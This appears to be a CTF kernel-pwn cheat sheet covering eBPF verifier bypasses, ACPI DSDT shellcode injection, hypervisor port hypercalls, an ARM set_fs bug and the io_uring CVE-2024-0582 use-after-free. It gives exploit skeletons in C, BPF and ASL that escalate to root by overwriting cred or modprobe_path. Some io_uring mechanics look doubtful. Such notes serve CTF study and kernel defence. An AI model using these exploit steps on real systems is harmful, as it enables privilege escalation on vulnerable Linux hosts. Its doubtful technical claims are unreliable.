# CTF Pwn - Kernel: Subsystem and Driver Bugs (eBPF, io_uring, ACPI, hypercalls)

## Kernel Heap Overflow via kmalloc Size Mismatch (PlaidCTF 2013)

**Key insight:** `struct file` is in kmalloc-256 and contains `f_op` (function pointer table). Corrupting `f_op` to a fake vtable gives control over any file operation (`read`, `write`, `ioctl`). The attacker triggers the hijacked operation via the corrupted file descriptor.

## eBPF Verifier Bypass Exploitation (UIUCTF 2021, D^3CTF 2022)

Exploit mismatches between the eBPF verifier's static analysis and runtime behavior to achieve arbitrary kernel read/write.

```c
// Pattern: Verifier tracks register states differently from hardware
// Example: Right-shift desynchronization (D^3CTF 2022)
// Verifier thinks: shr reg, 64 -> reg = 0
// Hardware does:   shr reg, 64 -> reg = original_value (shift >= width = undefined)

// Step 1: Create desynchronized register
BPF_ALU64_IMM(BPF_RSH, BPF_REG_7, 64),  // verifier: R7=0, runtime: R7=1

// Step 2: Use desync to bypass ALU sanitizer
BPF_ALU64_IMM(BPF_MUL, BPF_REG_7, offset),  // verifier: 0*offset=0, runtime: 1*offset=offset

// Step 3: Add to map pointer for OOB access
BPF_ALU64_REG(BPF_ADD, BPF_REG_0, BPF_REG_7),  // verifier allows (adding 0)
// Runtime: map_ptr + offset -> arbitrary kernel memory access

// Step 4: Read/write kernel memory, overwrite modprobe_path or cred struct
```

```bash
# eBPF exploitation workflow:
# 1. Find verifier vs runtime mismatch (RSH, bounds tracking, helper params)
# 2. Create register with verifier_value != runtime_value
# 3. Use desync register to bypass pointer arithmetic checks
# 4. Achieve arbitrary read via map value OOB
# 5. Leak kernel base from adjacent slab objects
# 6. Arbitrary write to modprobe_path or current->cred

# Helper function overflow variant (d3bpf-v2):
# bpf_skb_load_bytes(skb, offset, stack_buf, len)
# Verifier checks len <= 512, but desync makes runtime len huge
# Stack buffer overflow -> ROP to commit_creds(init_cred)

# KASLR bypass via eBPF:
# Trigger controlled oops -> dmesg leaks kernel addresses
# Or: read adjacent slab objects containing kernel pointers
```

**Key insight:** eBPF verifier bugs create a "type confusion" between static analysis and runtime. The pattern is always: (1) find operation where verifier prediction differs from hardware, (2) multiply the difference to create useful offsets, (3) add to map pointer for kernel memory access. Check kernel changelogs for eBPF verifier patches -- each patch implies a prior exploitable bug.

## User-Kernel-Hypervisor Chain via I/O Port Hypercalls (HITCON 2018)

**Key insight:** The more privilege rings a challenge stacks, the more important it is to map *where data must live* versus *where code must run*. HITCON Abyss enforced a kernel whitelist on userspace hypercalls, but kernel code itself could still poke the hypervisor ports directly. The same pattern recurs in real VM escapes: a guest kernel primitive plus an I/O-port write reaches the VMM without going through the guest's own syscall table. When attacking `kvm_guest_enter` style hypervisors, look for memory-mapped I/O regions or port ranges that the VMM traps — they are hypercalls in disguise and often lack the argument sanitisation that formal hypercall interfaces require.

## ACPI DSDT Shellcode Injection for Privilege Escalation (hxp 2018)

```asl
OperationRegion (PWDN, SystemMemory, 0x1241000, 0x400)
Field (PWDN, AnyAcc, NoLock, Preserve) { JMPA, 0x400 }
JMPA = Buffer () { 0x41, 0x55, 0x41, 0x54, 0x48, /* shellcode */ }

OperationRegion (NISC, SystemMemory, 0x104ac24, 96)
Field (NISC, AnyAcc, NoLock, Preserve) { NICD, 768 }
NICD = Buffer () { 0x48, 0xc7, 0xc0, /* patched commit_creds prologue */ }
```

**Key insight:** ACPI AML runs with direct physical memory access before normal kernel protections are active. When the challenge lets you supply DSDT/SSDT bytes, `SystemMemory` `OperationRegion` is a kernel-write primitive bigger than most explicit kernel bugs.

## ARM fcntl64 set_fs() CVE-2015-8966 Pipe Exfil (Insomnihack 2019)

**Pattern:** Bug: `fcntl64` on ARM Linux set `KERNEL_DS` via `set_fs()` and never restored it. Exploit: fork a child that calls `fcntl64`, then have the child write arbitrary kernel addresses through a pipe; parent reads the pipe back. Direct reads of MMU regions panic, so pipes act as a safe shim.

## io_uring PBUF_RING Use-After-Free — CVE-2024-0582 (KernelCTF 2024)

**Vulnerability:** `io_uring` buffer ring registration (`IORING_REGISTER_PBUF_RING` / `IORING_UNREGISTER_PBUF_RING`) mishandles the lifetime of `io_buffer_list` / `io_buffer` objects. Unregister frees the ring while in-flight `PROVIDE_BUFFERS` requests still hold a reference, leading to UAF. Patched Feb 2024 (`io_uring: fix UAF on pbuf ring`).

**Critical distinction — PBUF_RING (kernel-registered) vs userspace SQE:**

| Aspect | PBUF_RING (`IORING_REGISTER_PBUF_RING`) | Userspace SQE (`IORING_OP_PROVIDE_BUFFERS`) |
|--------|------------------------------------------|---------------------------------------------|
| Backing | Kernel-allocated `io_buffer_list` registered via `io_uring_register()`; kernel tracks refcount | Userspace-mapped SQ ring; entry is a raw `struct io_uring_sqe` copied via `copy_from_user()` |
| Lifetime | Managed by `io_buffer_list.ref` — must survive until all `provide_buffers` complete | Ephemeral — SQE consumed synchronously in `io_submit_sqe()` |
| Bug surface | `io_unregister_pbuf_ring()` drops `bl->ref` and `kfree(bl)` without waiting for pending `IORING_OP_PROVIDE_BUFFERS` that still dereference `bl->buf_ring` | Not vulnerable — SQE is stack-copied; no persistent pointer |
| Exploit path | Register PBUF_RING → spray `PROVIDE_BUFFERS` that block on `io_buffer` → unregister ring (UAF free) → reallocate `bl` with controlled data → complete blocked requests → kernel writes attacker-controlled `bid`/`resv` to freed `io_buffer` → type confusion / ROP | Cannot reallocate SQE ring entry; no UAF primitive |

**Exploit pattern (KernelCTF 2024):**

```c
// 1. Register a PBUF_RING of size 0x1000
struct io_uring_params p = {};
int ring_fd = io_uring_setup(8, &p);
struct io_uring_buf_ring *br;
posix_memalign((void**)&br, 4096, 4096);
io_uring_register_buf_ring(ring_fd, &(struct io_uring_buf_reg){
    .ring_addr = (unsigned long)br,
    .ring_entries = 16,
    .bgid = 1,
});

// 2. Spray blocking PROVIDE_BUFFERS that pin the ring
for (int i = 0; i < 16; i++) {
    struct io_uring_sqe *sqe = &sqes[i];
    io_uring_prep_provide_buffers(sqe, br, 0, 16, 1, 0);
    sqe->flags |= IOSQE_IO_LINK; // keep request pending
}
io_uring_submit(ring_fd);

// 3. Unregister while requests are still in-flight → UAF free of io_buffer_list
io_uring_unregister_buf_ring(ring_fd, 1); // kfree(bl) but sqes still reference bl->bufs

// 4. Heap spray to reclaim UAF slot (e.g., msg_msg, seq_operations, cred)
spray_kmalloc_1024(controlled_data); // reclaim io_buffer_list with fake buf_ring pointer

// 5. Complete pending requests — kernel writes to reclaimed buffer as if it were buf_ring
//    → arbitrary kernel write (controlled bid offset) or info leak via IORING_OP_READ
```

**Key primitives:**
- **Leak:** Free ring then `IORING_OP_READ` from pending `provide_buffers` leaks reclaimed heap content (contains `msg_msg` `m_list` pointers → kheap/kaslr).
- **Write:** Reclaim with `cred` or `modprobe_path` adjacent object; completing the request overwrites `uid` or function pointer.

**Detection & fix check:**
```bash
# Vulnerable kernels: 6.4 - 6.6.13, 6.7 prior to 6.7.2
uname -r
# Check patch: io_uring/io_uring.c should have io_buffer_list_put() + synchronize
grep -n "io_buffer_list_put\|pbuf.*ref" io_uring/register.c
```

**Key insight:** The bug is *only* in the **kernel-registered PBUF_RING** path (`register`/`unregister`), not the generic userspace SQE `PROVIDE_BUFFERS` path. Many public PoCs confuse the two and attempt to free the SQ ring itself (which is just `mmap`'d userspace memory). Successful exploitation must use `IORING_REGISTER_PBUF_RING` to allocate a kernel `io_buffer_list`, then race `UNREGISTER` against pending `PROVIDE_BUFFERS` — that race is where the UAF lives.

**References:** CVE-2024-0582, KernelCTF 2024, patch `f0b09d80f55e` (Feb 2024).
